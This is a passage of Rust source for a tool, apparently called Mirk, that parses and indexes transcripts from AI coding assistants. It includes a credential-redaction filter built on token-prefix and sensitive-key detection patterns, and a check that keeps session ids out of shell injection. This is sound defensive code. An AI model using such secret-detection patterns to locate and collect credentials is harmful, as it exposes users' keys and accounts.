use anyhow::{Context, Result};
use mirk_core::estimate_tokens;
use serde::{Deserialize, Serialize};
use serde_json::Value;
use sha2::Digest;
use std::collections::{BTreeSet, HashMap, HashSet};
use std::path::{Path, PathBuf};

/// External AI coding tools whose local transcripts Mirk can discover, index, and hand off across.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Hash, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum ExternalAgentSource {
    Mirk,
    ClaudeCode,
    /// Regular chats of the Claude app (claude.ai / Claude Desktop), imported from the
    /// official data export.
    ClaudeApp,
    Antigravity,
    CodexCli,
    GeminiCli,
    CursorIde,
}

impl ExternalAgentSource {
    pub fn as_str(self) -> &'static str {
        match self {
            Self::Mirk => "mirk",
            Self::ClaudeCode => "claude_code",
            Self::ClaudeApp => "claude_app",
            Self::Antigravity => "antigravity",
            Self::CodexCli => "codex_cli",
            Self::GeminiCli => "gemini_cli",
            Self::CursorIde => "cursor_ide",
        }
    }

    pub fn display_name(self) -> &'static str {
        match self {
            Self::Mirk => "Mirk",
            Self::ClaudeCode => "Claude Code",
            Self::ClaudeApp => "Claude app",
            Self::Antigravity => "Antigravity",
            Self::CodexCli => "Codex CLI",
            Self::GeminiCli => "Gemini CLI",
            Self::CursorIde => "Cursor",
        }
    }
}

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct ImportedTurn {
    pub role: String,
    pub content: String,
    pub model_hint: Option<String>,
    pub tool_actions: Vec<String>,
    pub timestamp: Option<String>,
    /// Stable per-source message identity (transcript uuid / message id); `None` = derive one
    /// from the content (see [`ImportedAgentSession::assign_missing_keys`]).
    #[serde(default)]
    pub key: Option<String>,
}

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct ImportedAgentSession {
    pub source: ExternalAgentSource,
    pub external_session_id: String,
    pub folder: String,
    #[serde(default)]
    pub working_dir: Option<String>,
    pub title: String,
    pub resume_cmd: Option<String>,
    pub subagent_count: usize,
    pub touched_files: Vec<String>,
    pub turns: Vec<ImportedTurn>,
    pub transcript_path: String,
    /// Malformed lines skipped while parsing the transcript.
    #[serde(default)]
    pub bad_lines: usize,
}

/// Compact cross-agent handoff state capsule compiled when transferring an interrupted or
/// quota-exhausted session (e.g., `Claude Code` -> `Gemini` or `Antigravity` -> `ChatGPT`).
#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct HandoffCapsule {
    pub from_source: String,
    pub to_model_name: String,
    pub to_effort: String,
    pub objective: String,
    pub key_decisions: Vec<String>,
    pub touched_files: Vec<String>,
    pub raw_transcript_tokens: usize,
    pub capsule_tokens: usize,
    pub saved_tokens_pct: f64,
    pub system_handoff_prompt: String,
}

const REDACTED_SECRET: &str = "[REDACTED_SECRET]";

/// Largest transcript file / uploaded payload that will be read into memory (128 MiB).
pub const MAX_TRANSCRIPT_BYTES: usize = 128 * 1024 * 1024;

/// Reads a transcript file with a hard size cap and lossy UTF-8 decoding (a single stray invalid
/// byte must not make the whole transcript unreadable).
fn read_transcript_lossy(path: &Path) -> Result<String> {
    use std::io::Read;
    let file = std::fs::File::open(path)?;
    let len = file.metadata()?.len();
    if len > MAX_TRANSCRIPT_BYTES as u64 {
        anyhow::bail!(
            "transcript is {len} bytes, larger than the {MAX_TRANSCRIPT_BYTES} byte import limit"
        );
    }
    // Re-check while reading: the file may grow between `metadata` and the read.
    let mut buf = Vec::new();
    file.take(MAX_TRANSCRIPT_BYTES as u64 + 1)
        .read_to_end(&mut buf)?;
    if buf.len() > MAX_TRANSCRIPT_BYTES {
        anyhow::bail!("transcript exceeds the {MAX_TRANSCRIPT_BYTES} byte import limit");
    }
    Ok(String::from_utf8_lossy(&buf).into_owned())
}

/// Session ids end up in copy-paste shell commands (`claude --resume <id>`): accept only a
/// conservative alphabet.
fn is_safe_resume_id(id: &str) -> bool {
    !id.is_empty()
        && id.len() <= 128
        && id
            .chars()
            .all(|c| c.is_ascii_alphanumeric() || c == '-' || c == '_')
}

/// Redacts credentials before local transcript turns or SDK replies are persisted into
/// Mirk's workspace store:
/// - PEM private-key blocks,
/// - `Authorization: Bearer|Basic <value>` style credentials,
/// - values of sensitive keys (`password=…`, `"api_key": "…"`, `CLIENT_SECRET: …`),
/// - well-known token formats (`sk-…`, `ghp_…`, `github_pat_…`, `glpat-…`, `xox?-…`,
///   `npm_…`, `hf_…`, `pypi-…`, Stripe live keys, `AIza…`, `ya29.…`, `1//0…`,
///   AWS `AKIA…`/`ASIA…` key ids and JWTs),
/// - passwords embedded in URLs (`postgres://user:pass@host/db`),
/// - `Cookie:` / `Set-Cookie:` header values.
///
/// This is a best-effort heuristic filter, not a guarantee: unknown secret formats can still pass.
pub fn redact_sensitive_text(input: &str) -> String {
    let text = redact_pem_private_keys(input);
    let text = redact_url_credentials(&text);
    let text = redact_auth_schemes(&text);
    let text = redact_sensitive_key_values(&text);
    redact_token_literals(&text)
}

fn is_word_byte(b: u8) -> bool {
    b.is_ascii_alphanumeric() || b == b'_' || b == b'-'
}

fn redact_pem_private_keys(input: &str) -> String {
    const BEGIN: &str = "-----BEGIN ";
    const END: &str = "-----END ";
    let mut out = String::with_capacity(input.len());
    let mut rest = input;
    while let Some(start) = rest.find(BEGIN) {
        let label_start = start + BEGIN.len();
        let Some(label_len) = rest[label_start..].find("-----") else {
            break;
        };
        let label = &rest[label_start..label_start + label_len];
        let header_end = label_start + label_len + 5;
        if label.len() > 48 || !label.contains("PRIVATE KEY") {
            out.push_str(&rest[..header_end]);
            rest = &rest[header_end..];
            continue;
        }
        out.push_str(&rest[..start]);
        out.push_str("[REDACTED_PRIVATE_KEY]");
        let tail = &rest[header_end..];
        rest = match tail.find(END) {
            Some(e) => {
                let footer = e + END.len();
                match tail[footer..].find("-----") {
                    Some(f) => &tail[footer + f + 5..],
                    None => "",
                }
            }
            // truncated key: drop everything after the header
            None => "",
        };
    }
    out.push_str(rest);
    out
}

/// `scheme://user:password@host/...`: keep the user name, hide the password.
fn redact_url_credentials(input: &str) -> String {
    let b = input.as_bytes();
    let mut out = String::with_capacity(input.len());
    let mut copied = 0;
    let mut search_from = 0;
    while let Some(rel) = input[search_from..].find("://") {
        let auth_start = search_from + rel + 3;
        search_from = auth_start;
        // the scheme must look like one (`postgres`, `https`, `redis+ssl`, ...)
        let scheme_ok = rel > 0
            && search_from >= 4
            && input[..auth_start - 3]
                .bytes()
                .next_back()
                .is_some_and(|c| c.is_ascii_alphanumeric());
        if !scheme_ok {
            continue;
        }
        let mut end = auth_start;
        while end < b.len() && !b"/?#\"'` \t\r\n<>".contains(&b[end]) {
            end += 1;
        }
        let authority = &input[auth_start..end];
        let Some(at) = authority.rfind('@') else {
            continue;
        };
        let userinfo = &authority[..at];
        let Some(colon) = userinfo.find(':') else {
            continue;
        };
        let password = &userinfo[colon + 1..];
        if password.is_empty() || password.starts_with("[REDACTED") {
            continue;
        }
        let pw_start = auth_start + colon + 1;
        let pw_end = auth_start + at;
        out.push_str(&input[copied..pw_start]);
        out.push_str(REDACTED_SECRET);
        copied = pw_end;
        search_from = end;
    }
    out.push_str(&input[copied..]);
    out
}

/// `Bearer <token>` / `Basic <base64>`: keep the scheme word, hide the credential.
fn redact_auth_schemes(input: &str) -> String {
    let bytes = input.as_bytes();
    let lower = input.to_ascii_lowercase();
    let lower = lower.as_bytes();
    let mut out = String::with_capacity(input.len());
    let mut copied = 0;
    let mut i = 0;
    while i < bytes.len() {
        let at_boundary = i == 0 || !is_word_byte(bytes[i - 1]);
        let scheme_len = ["bearer ", "basic "]
            .iter()
            .find(|kw| at_boundary && lower[i..].starts_with(kw.as_bytes()))
            .map(|kw| kw.len());
        if let Some(len) = scheme_len {
            let mut j = i + len;
            while j < bytes.len() && bytes[j] == b' ' {
                j += 1;
            }
            let value_start = j;
            while j < bytes.len()
                && (bytes[j].is_ascii_alphanumeric() || b"-._~+/=".contains(&bytes[j]))
            {
                j += 1;
            }
            let value = &bytes[value_start..j];
            let has_digit = value.iter().any(u8::is_ascii_digit);
            if (value.len() >= 8 && has_digit) || value.len() >= 24 {
                out.push_str(&input[copied..value_start]);
                out.push_str(REDACTED_SECRET);
                copied = j;
                i = j;
                continue;
            }
        }
        i += 1;
    }
    out.push_str(&input[copied..]);
    out
}

const SENSITIVE_KEY_SUFFIXES: &[&str] = &[
    "password",
    "passwd",
    "passphrase",
    "secret",
    "token",
    "apikey",
    "api_key",
    "api-key",
    "accesskey",
    "access_key",
    "private_key",
    "privatekey",
    "secret_key",
    "client_secret",
    "cookie",
    "credential",
    "credentials",
];

fn looks_like_secret_value(value: &str, quoted: bool) -> bool {
    let v = value.trim();
    if v.chars().count() < 4 || v.starts_with("[REDACTED") {
        return false;
    }
    let lower = v.to_ascii_lowercase();
    if matches!(
        lower.as_str(),
        "null"
            | "none"
            | "nil"
            | "true"
            | "false"
            | "undefined"
            | "string"
            | "required"
            | "optional"
    ) {
        return false;
    }
    // placeholders and references: <token>, ${TOKEN}, {{ secret }}, $TOKEN, %TOKEN%, xxxx, ****
    if v.starts_with(['<', '$', '%', '{']) {
        return false;
    }
    let first = v.chars().next().unwrap_or(' ');
    if v.chars().all(|c| c == first) {
        return false;
    }
    if lower.starts_with("your") || lower.contains("example") || lower.contains("placeholder") {
        return false;
    }
    if quoted {
        return true;
    }
    // unquoted values: only literal-looking secrets, not code expressions like `Token::new()`
    if v.contains(['(', ')']) {
        return false;
    }
    if v.chars().any(|c| c.is_ascii_digit()) {
        return true;
    }
    // A long plain lowercase word after a password-like key (`password: correcthorsebatterystaple`)
    // is a literal secret; identifiers (snake_case, `a.b`, `A::b`, camelCase, `TypeName`) are not.
    v.len() >= 8 && v.bytes().all(|c| c.is_ascii_lowercase())
}

/// `password=…`, `api_key: …`, `"client_secret": "…"`, `TOKEN := "…"`, `secret => '…'`.
fn redact_sensitive_key_values(input: &str) -> String {
    let b = input.as_bytes();
    let n = b.len();
    let mut out = String::with_capacity(n);
    let mut copied = 0;
    let mut i = 0;
    while i < n {
        let starts_key =
            (b[i].is_ascii_alphabetic() || b[i] == b'_') && (i == 0 || !is_word_byte(b[i - 1]));
        if !starts_key {
            i += 1;
            continue;
        }
        let mut j = i;
        while j < n && is_word_byte(b[j]) {
            j += 1;
        }
        let key_end = j;
        let key = input[i..key_end].to_ascii_lowercase();
        if !SENSITIVE_KEY_SUFFIXES.iter().any(|s| key.ends_with(s)) {
            i = key_end;
            continue;
        }
        if j < n && (b[j] == b'"' || b[j] == b'\'') {
            j += 1;
        }
        while j < n && (b[j] == b' ' || b[j] == b'\t') {
            j += 1;
        }
        if j >= n || !(b[j] == b':' || b[j] == b'=') {
            i = key_end;
            continue;
        }
        let sep = b[j];
        j += 1;
        if j < n && sep == b'=' && b[j] == b'=' {
            // comparison, not an assignment
            i = key_end;
            continue;
        }
        if j < n && ((sep == b':' && b[j] == b'=') || (sep == b'=' && b[j] == b'>')) {
            j += 1;
        }
        while j < n && (b[j] == b' ' || b[j] == b'\t') {
            j += 1;
        }
        let quote = (j < n && matches!(b[j], b'"' | b'\'' | b'`')).then(|| b[j]);
        let value_start = if quote.is_some() { j + 1 } else { j };
        let mut value_end = value_start;
        match quote {
            Some(q) => {
                while value_end < n && b[value_end] != q && b[value_end] != b'\n' {
                    if b[value_end] == b'\\' {
                        value_end += 1;
                    }
                    value_end += 1;
                }
                value_end = value_end.min(n);
                // an escaped multi-byte char could leave us mid-character
                while !input.is_char_boundary(value_end) {
                    value_end += 1;
                }
            }
            None if key.ends_with("cookie") => {
                // `Cookie: a=1; b=2` / `Set-Cookie: sid=...; HttpOnly`: the whole header value.
                while value_end < n && b[value_end] != b'\n' && b[value_end] != b'\r' {
                    value_end += 1;
                }
            }
            None => {
                while value_end < n
                    && !b[value_end].is_ascii_whitespace()
                    && !b",;&)}]\"'`<>".contains(&b[value_end])
                {
                    value_end += 1;
                }
            }
        }
        let is_cookie_value = key.ends_with("cookie")
            && input[value_start..value_end].trim().len() >= 4
            && !input[value_start..value_end].starts_with("[REDACTED");
        if is_cookie_value
            || looks_like_secret_value(&input[value_start..value_end], quote.is_some())
        {
            out.push_str(&input[copied..value_start]);
            out.push_str(REDACTED_SECRET);
            copied = value_end;
        }
        i = value_end.max(key_end);
    }
    out.push_str(&input[copied..]);
    out
}

/// (prefix, minimum body length, extra body characters besides ASCII alphanumerics)
const TOKEN_PREFIXES: &[(&str, usize, &[u8])] = &[
    ("sk-ant-", 12, b"-_"),
    ("sk-proj-", 12, b"-_"),
    ("sk_live_", 12, b""),
    ("sk_test_", 12, b""),
    ("rk_live_", 12, b""),
    ("pk_live_", 12, b""),
    ("sk-", 16, b"-_"),
    ("github_pat_", 20, b"_"),
    ("ghp_", 20, b""),
    ("gho_", 20, b""),
    ("ghu_", 20, b""),
    ("ghs_", 20, b""),
    ("ghr_", 20, b""),
    ("glpat-", 16, b"-_"),
    ("xoxb-", 12, b"-"),
    ("xoxp-", 12, b"-"),
    ("xoxa-", 12, b"-"),
    ("xoxs-", 12, b"-"),
    ("xapp-", 12, b"-"),
    ("npm_", 20, b""),
    ("hf_", 20, b""),
    ("pypi-", 20, b"-_"),
    ("AIza", 24, b"-_"),
    ("ya29.", 20, b".-_"),
    ("1//0", 20, b"-_"),
    ("AKIA", 16, b""),
    ("ASIA", 16, b""),
];

fn secret_literal_end(text: &str, start: usize) -> Option<usize> {
    let b = text.as_bytes();
    let rest = &b[start..];

    // JWT: three base64url segments, header starts with `{"` => `eyJ`
    if rest.starts_with(b"eyJ") {
        let mut j = start;
        while j < b.len() && (is_word_byte(b[j]) || b[j] == b'.') {
            j += 1;
        }
        while j > start && b[j - 1] == b'.' {
            j -= 1;
        }
        let candidate = &text[start..j];
        let segments = candidate.split('.').filter(|s| !s.is_empty()).count();
        if candidate.matches('.').count() >= 2 && segments >= 3 && candidate.len() >= 40 {
            return Some(j);
        }
    }

    for (prefix, min_body, extra) in TOKEN_PREFIXES {
        if !rest.starts_with(prefix.as_bytes()) {
            continue;
        }
        let body_start = start + prefix.len();
        let mut j = body_start;
        while j < b.len() && (b[j].is_ascii_alphanumeric() || extra.contains(&b[j])) {
            j += 1;
        }
        while j > body_start && matches!(b[j - 1], b'.' | b'-' | b'_') {
            j -= 1;
        }
        let body = &b[body_start..j];
        let is_aws = matches!(*prefix, "AKIA" | "ASIA");
        let ok = if is_aws {
            body.len() == 16
                && body
                    .iter()
                    .all(|c| c.is_ascii_uppercase() || c.is_ascii_digit())
                && (j == b.len() || !b[j].is_ascii_alphanumeric())
        } else {
            let mixed =
                body.iter().any(u8::is_ascii_digit) && body.iter().any(u8::is_ascii_alphabetic);
            // OpenAI-style `sk-` keys without any digit still show up; accept a long purely
            // alphabetic body (kebab-case identifiers contain `-` and never qualify).
            let long_alpha =
                *prefix == "sk-" && body.len() >= 20 && body.iter().all(u8::is_ascii_alphabetic);
            body.len() >= *min_body && (mixed || long_alpha)
        };
        if ok {
            return Some(j);
        }
        // a longer, more specific prefix failed (e.g. `sk-ant-`): keep trying shorter ones
    }
    None
}

fn redact_token_literals(input: &str) -> String {
    let b = input.as_bytes();
    let mut out = String::with_capacity(input.len());
    let mut copied = 0;
    let mut i = 0;
    while i < b.len() {
        let at_boundary = i == 0 || !(is_word_byte(b[i - 1]) || b[i - 1] == b'.');
        if at_boundary && b[i].is_ascii_alphanumeric() {
            if let Some(end) = secret_literal_end(input, i) {
                out.push_str(&input[copied..i]);
                out.push_str(REDACTED_SECRET);
                copied = end;
                i = end;
                continue;
            }
        }
        i += 1;
    }
    out.push_str(&input[copied..]);
    out
}

/// Converts a VS Code `file://` workspace URI into a local path: percent-escapes are decoded
/// (as UTF-8), the leading `/` of POSIX paths is kept, and `file:///C:/x` becomes `C:/x`.
/// Non-file schemes (`vscode-remote://...`) are returned undecoded-as-is minus the scheme.
fn file_uri_to_path(uri: &str) -> String {
    let Some(rest) = uri.strip_prefix("file://") else {
        return percent_decode(uri);
    };
    // `file://host/path` carries an authority; `file:///path` has an empty one.
    let path = match rest.find('/') {
        Some(idx) => &rest[idx..],
        None => rest,
    };
    let decoded = percent_decode(path);
    let b = decoded.as_bytes();
    // `/C:/Users/x` -> `C:/Users/x`
    if b.len() >= 3 && b[0] == b'/' && b[1].is_ascii_alphabetic() && b[2] == b':' {
        return decoded[1..].to_string();
    }
    decoded
}

fn percent_decode(input: &str) -> String {
    let b = input.as_bytes();
    let mut out = Vec::with_capacity(b.len());
    let mut i = 0;
    while i < b.len() {
        if b[i] == b'%' && i + 2 < b.len() {
            let hi = (b[i + 1] as char).to_digit(16);
            let lo = (b[i + 2] as char).to_digit(16);
            if let (Some(hi), Some(lo)) = (hi, lo) {
                out.push((hi * 16 + lo) as u8);
                i += 3;
                continue;
            }
        }
        out.push(b[i]);
        i += 1;
    }
    String::from_utf8_lossy(&out).into_owned()
}

fn last_path_segment(raw_path: &str) -> Option<String> {
    raw_path
        .trim_end_matches(['/', '\\'])
        .rsplit(['/', '\\'])
        .find(|seg| !seg.is_empty() && !seg.ends_with(':'))
        .map(ToString::to_string)
}

fn looks_like_uuid(s: &str) -> bool {
    let b = s.as_bytes();
    b.len() == 36
        && b.iter().enumerate().all(|(i, c)| match i {
            8 | 13 | 18 | 23 => *c == b'-',
            _ => c.is_ascii_hexdigit(),
        })
}

/// Markers of Claude Code user rows that are slash-command / shell plumbing, not a prompt.
const CLAUDE_PLUMBING_PREFIXES: &[&str] = &[
    "<command-name>",
    "<command-message>",
    "<command-args>",
    "<local-command-stdout>",
    "<local-command-stderr>",
    "<local-command-caveat>",
    "<bash-input>",
    "<bash-stdout>",
    "<bash-stderr>",
    "<system-reminder>",
    "Caveat: The messages below were generated by the user while running local commands",
];

fn is_claude_plumbing(text: &str) -> bool {
    let t = text.trim_start();
    CLAUDE_PLUMBING_PREFIXES.iter().any(|p| t.starts_with(p))
}

fn title_from_text(text: &str) -> String {
    text.lines()
        .map(str::trim)
        .find(|l| !l.is_empty())
        .unwrap_or("")
        .chars()
        .take(60)
        .collect()
}

fn dedup_keep_order(items: Vec<String>) -> Vec<String> {
    let mut seen = BTreeSet::new();
    items
        .into_iter()
        .filter(|i| seen.insert(i.clone()))
        .collect()
}

/// One Claude Code transcript row that survived filtering, before API-response merging.
struct ClaudeItem {
    role: &'static str,
    text: Vec<String>,
    tools: Vec<String>,
    model: Option<String>,
    timestamp: Option<String>,
    key: Option<String>,
}

/// Parses a Claude Code `~/.claude/projects/<project-slug>/<session-uuid>.jsonl` transcript file
/// and inspects optional sibling `<session-uuid>/subagents/agent-*.jsonl` files.
pub fn parse_claude_code_jsonl_file(path: &Path) -> Result<Option<ImportedAgentSession>> {
    let raw = read_transcript_lossy(path)
        .with_context(|| format!("Failed reading Claude Code transcript {:?}", path))?;
    parse_claude_code_jsonl_str(path, &raw, true)
}

/// Parses Claude Code JSONL `raw` content. `path` only provides naming metadata; the filesystem
/// is touched (sibling `subagents/` directory, parent folder name) only when `from_disk` is set,
/// so uploaded payloads can be parsed without ever being written to a temp file.
///
/// Real Claude Code transcripts contain far more than the conversation: `isMeta` rows
/// (injected reminders), `isSidechain` rows (sub-agent chatter), slash-command plumbing,
/// compaction summaries, `tool_result` echoes, and one assistant API response spread over
/// several rows sharing a `message.id`. Only the visible conversation is imported; abandoned
/// branches of the `parentUuid` tree (rewound / edited prompts) are dropped.
fn parse_claude_code_jsonl_str(
    path: &Path,
    raw: &str,
    from_disk: bool,
) -> Result<Option<ImportedAgentSession>> {
    let stem = path
        .file_stem()
        .and_then(|s| s.to_str())
        .unwrap_or("claude-session")
        .to_string();

    // Count subagent JSONL files in sibling `<session-uuid>/subagents/` if present
    let mut subagent_count = 0usize;
    if let Some(parent) = path.parent().filter(|_| from_disk) {
        let sub_dir = parent.join(&stem).join("subagents");
        if let Ok(entries) = std::fs::read_dir(sub_dir) {
            subagent_count = entries
                .filter_map(|e| e.ok())
                .filter(|e| e.path().extension().and_then(|x| x.to_str()) == Some("jsonl"))
                .count();
        }
    }

    let mut folder = path
        .parent()
        .filter(|_| from_disk)
        .and_then(|p| p.file_name())
        .and_then(|s| s.to_str())
        .map(decode_claude_project_slug)
        .unwrap_or_else(|| "claude-project".to_string());

    let mut bad_lines = 0usize;
    let mut rows: Vec<Value> = Vec::new();
    for line in raw.lines().filter(|l| !l.trim().is_empty()) {
        match serde_json::from_str::<Value>(line) {
            Ok(v) => rows.push(v),
            Err(_) => bad_lines += 1,
        }
    }

    // parentUuid tree: find the active branch (leaf -> root) and drop rows that hang off it on
    // an abandoned side branch. Rows whose ancestry is disconnected from the active branch
    // (e.g. history before a compaction) are kept.
    let parent_of: HashMap<&str, Option<&str>> = rows
        .iter()
        .filter_map(|r| {
            let uuid = r.get("uuid").and_then(Value::as_str)?;
            Some((uuid, r.get("parentUuid").and_then(Value::as_str)))
        })
        .collect();
    let leaf = rows
        .iter()
        .rev()
        .filter(|r| {
            matches!(
                r.get("type").and_then(Value::as_str),
                Some("user" | "assistant")
            ) && r.get("isSidechain").and_then(Value::as_bool) != Some(true)
        })
        .find_map(|r| r.get("uuid").and_then(Value::as_str));
    let mut active: HashSet<&str> = HashSet::new();
    if let Some(mut cur) = leaf {
        while active.insert(cur) {
            match parent_of.get(cur).copied().flatten() {
                Some(p) if parent_of.contains_key(p) => cur = p,
                _ => break,
            }
        }
    }
    let mut verdict: HashMap<&str, bool> = HashMap::new();
    let mut is_abandoned = |uuid: &str| -> bool {
        if active.is_empty() || active.contains(uuid) {
            return false;
        }
        let mut chain: Vec<&str> = Vec::new();
        let mut cur = uuid;
        let mut result = false;
        for _ in 0..100_000 {
            if let Some(v) = verdict.get(cur) {
                result = *v;
                break;
            }
            if active.contains(cur) {
                result = true;
                break;
            }
            chain.push(cur);
            match parent_of.get(cur).copied().flatten() {
                Some(p) if parent_of.contains_key(p) => cur = p,
                _ => break,
            }
        }
        // `chain` holds borrowed slices of `rows`; reuse them for memoisation.
        for c in chain {
            if let Some((k, _)) = parent_of.get_key_value(c) {
                verdict.insert(k, result);
            }
        }
        result
    };

    let mut first_session_id: Option<String> = None;
    let mut working_dir: Option<String> = None;
    let mut ai_title: Option<String> = None;
    let mut summary_title: Option<String> = None;
    let mut touched_files = BTreeSet::new();
    let mut items: Vec<ClaudeItem> = Vec::new();
    let mut by_message_id: HashMap<String, usize> = HashMap::new();

    for val in &rows {
        if first_session_id.is_none() {
            if let Some(sid) = val.get("sessionId").and_then(Value::as_str) {
                if !sid.is_empty() {
                    first_session_id = Some(sid.to_string());
                }
            }
        }
        if working_dir.is_none() {
            if let Some(cwd) = val.get("cwd").and_then(Value::as_str) {
                if !cwd.is_empty() {
                    working_dir = Some(cwd.to_string());
                    if let Some(base) = last_path_segment(cwd) {
                        folder = base;
                    }
                }
            }
        }

        let entry_type = val.get("type").and_then(Value::as_str).unwrap_or("");
        match entry_type {
            "ai-title" => {
                // Field name not verified against a real file: accept the plausible spellings.
                if let Some(t) = ["aiTitle", "ai_title", "title"]
                    .iter()
                    .find_map(|k| val.get(*k).and_then(Value::as_str))
                    .map(str::trim)
                    .filter(|t| !t.is_empty())
                {
                    ai_title = Some(t.chars().take(80).collect());
                }
                continue;
            }
            "summary" => {
                if let Some(t) = val
                    .get("summary")
                    .and_then(Value::as_str)
                    .map(str::trim)
                    .filter(|t| !t.is_empty())
                {
                    summary_title = Some(t.chars().take(80).collect());
                }
                continue;
            }
            "user" | "assistant" => {}
            _ => continue,
        }
        let flag = |k: &str| val.get(k).and_then(Value::as_bool) == Some(true);
        if flag("isSidechain")
            || flag("isMeta")
            || flag("isCompactSummary")
            || flag("isVisibleInTranscriptOnly")
        {
            continue;
        }
        let uuid = val.get("uuid").and_then(Value::as_str);
        if uuid.is_some_and(&mut is_abandoned) {
            continue;
        }

        let timestamp = val
            .get("timestamp")
            .and_then(Value::as_str)
            .map(ToString::to_string);
        let msg = val.get("message").unwrap_or(val);
        let model = msg
            .get("model")
            .and_then(Value::as_str)
            .filter(|m| !m.starts_with('<'))
            .map(ToString::to_string);
        let mut text_parts = Vec::new();
        let mut tools = Vec::new();

        if let Some(s) = msg.get("content").and_then(Value::as_str) {
            if !(entry_type == "user" && is_claude_plumbing(s)) {
                text_parts.push(redact_sensitive_text(s));
            }
        } else if let Some(arr) = msg.get("content").and_then(Value::as_array) {
            for item in arr {
                match item.get("type").and_then(Value::as_str) {
                    Some("text") => {
                        if let Some(t) = item.get("text").and_then(Value::as_str) {
                            if !(entry_type == "user" && is_claude_plumbing(t)) {
                                text_parts.push(redact_sensitive_text(t));
                            }
                        }
                    }
                    Some("tool_use") if entry_type == "assistant" => {
                        let name = item.get("name").and_then(Value::as_str).unwrap_or("tool");
                        tools.push(name.to_string());
                        if let Some(fp) = item.get("input").and_then(|inp| {
                            inp.get("file_path")
                                .or_else(|| inp.get("path"))
                                .and_then(Value::as_str)
                        }) {
                            touched_files.insert(fp.to_string());
                        }
                    }
                    // `thinking`, `tool_result`, images: not part of the visible conversation.
                    _ => {}
                }
            }
        }
        let text_parts: Vec<String> = text_parts
            .into_iter()
            .map(|t| t.trim().to_string())
            .filter(|t| !t.is_empty())
            .collect();
        if text_parts.is_empty() && tools.is_empty() {
            continue;
        }

        if entry_type == "assistant" {
            let msg_id = msg
                .get("id")
                .and_then(Value::as_str)
                .filter(|s| !s.is_empty());
            if let Some(id) = msg_id {
                if let Some(&idx) = by_message_id.get(id) {
                    let item = &mut items[idx];
                    item.text.extend(text_parts);
                    item.tools.extend(tools);
                    if item.model.is_none() {
                        item.model = model;
                    }
                    continue;
                }
                by_message_id.insert(id.to_string(), items.len());
            }
            items.push(ClaudeItem {
                role: "assistant",
                text: text_parts,
                tools,
                model,
                timestamp,
                key: msg_id.or(uuid).map(|id| format!("cc:{id}")),
            });
        } else {
            items.push(ClaudeItem {
                role: "user",
                text: text_parts,
                tools: Vec::new(),
                model: None,
                timestamp,
                key: uuid.map(|u| format!("cc:{u}")),
            });
        }
    }

    // Second pass: tool-only assistant responses are folded into the next assistant answer
    // (a "Tools run" bubble remains only when no answer follows before the next user prompt).
    let mut turns: Vec<ImportedTurn> = Vec::new();
    let mut pending_tools: Vec<String> = Vec::new();
    let mut pending_meta: Option<(Option<String>, Option<String>, Option<String>)> = None;
    fn flush(
        turns: &mut Vec<ImportedTurn>,
        pending_tools: &mut Vec<String>,
        pending_meta: &mut Option<(Option<String>, Option<String>, Option<String>)>,
    ) {
        if pending_tools.is_empty() {
            return;
        }
        let tools = dedup_keep_order(std::mem::take(pending_tools));
        let (model, ts, key) = pending_meta.take().unwrap_or((None, None, None));
        turns.push(ImportedTurn {
            role: "assistant".to_string(),
            content: format!("Tools run: {}", tools.join(", ")),
            model_hint: model,
            tool_actions: tools,
            timestamp: ts,
            key: key.map(|k| format!("{k}:tools")),
        });
    }
    for item in items {
        let content = item.text.join("\n\n");
        if item.role == "user" {
            flush(&mut turns, &mut pending_tools, &mut pending_meta);
            turns.push(ImportedTurn {
                role: "user".to_string(),
                content,
                model_hint: None,
                tool_actions: Vec::new(),
                timestamp: item.timestamp,
                key: item.key,
            });
        } else if content.is_empty() {
            if pending_meta.is_none() {
                pending_meta = Some((item.model, item.timestamp, item.key));
            }
            pending_tools.extend(item.tools);
        } else {
            let mut tools = std::mem::take(&mut pending_tools);
            pending_meta = None;
            tools.extend(item.tools);
            turns.push(ImportedTurn {
                role: "assistant".to_string(),
                content,
                model_hint: item.model,
                tool_actions: dedup_keep_order(tools),
                timestamp: item.timestamp,
                key: item.key,
            });
        }
    }
    flush(&mut turns, &mut pending_tools, &mut pending_meta);

    if turns.is_empty() {
        return Ok(None);
    }

    // The file name is the session id `claude --resume` wants; `sessionId` values inside a file
    // can belong to the session it was resumed/forked from.
    let session_id = if from_disk && looks_like_uuid(&stem) {
        stem
    } else {
        first_session_id.unwrap_or(stem)
    };
    let title = ai_title
        .or(summary_title)
        .or_else(|| {
            turns
                .iter()
                .find(|t| t.role == "user")
                .map(|t| title_from_text(&t.content))
                .filter(|t| !t.is_empty())
        })
        .unwrap_or_else(|| "Claude Code session".to_string());

    Ok(Some(ImportedAgentSession {
        source: ExternalAgentSource::ClaudeCode,
        resume_cmd: is_safe_resume_id(&session_id).then(|| format!("claude --resume {session_id}")),
        external_session_id: session_id,
        folder,
        working_dir,
        title,
        subagent_count,
        touched_files: touched_files.into_iter().collect(),
        turns,
        transcript_path: path.to_string_lossy().to_string(),
        bad_lines,
    }))
}

/// Mirk's own `codex exec` / `gemini -p` runs (with prior turns) start with this preamble; the
/// CLI's own session record of such a run must not come back as a separate chat.
pub const MIRK_CONTEXT_PROMPT_MARKER: &str =
    "Below are the previous conversation turns in this project.";

/// Instruction / environment preambles Codex records as ordinary user messages.
const CODEX_BOILERPLATE_PREFIXES: &[&str] = &[
    "<environment_context>",
    "<user_instructions>",
    "<permissions instructions>",
    "<permissions_instructions>",
    "<collaboration_mode>",
    "<INSTRUCTIONS>",
    "# AGENTS.md instructions",
];

fn is_codex_boilerplate(text: &str) -> bool {
    let t = text.trim_start();
    CODEX_BOILERPLATE_PREFIXES.iter().any(|p| t.starts_with(p))
}

/// Parses an Antigravity or Codex / Gemini JSONL transcript file into a unified `ImportedAgentSession`.
pub fn parse_generic_agent_jsonl_file(
    path: &Path,
    source: ExternalAgentSource,
    default_folder: &str,
) -> Result<Option<ImportedAgentSession>> {
    let raw = read_transcript_lossy(path)
        .with_context(|| format!("Failed reading {:?} transcript {:?}", source, path))?;
    parse_generic_agent_jsonl_str(path, &raw, source, default_folder)
}

fn parse_generic_agent_jsonl_str(
    path: &Path,
    raw: &str,
    source: ExternalAgentSource,
    default_folder: &str,
) -> Result<Option<ImportedAgentSession>> {
    let mut session_id = path
        .file_stem()
        .and_then(|s| s.to_str())
        .unwrap_or("ext-session")
        .to_string();
    if session_id == "transcript" {
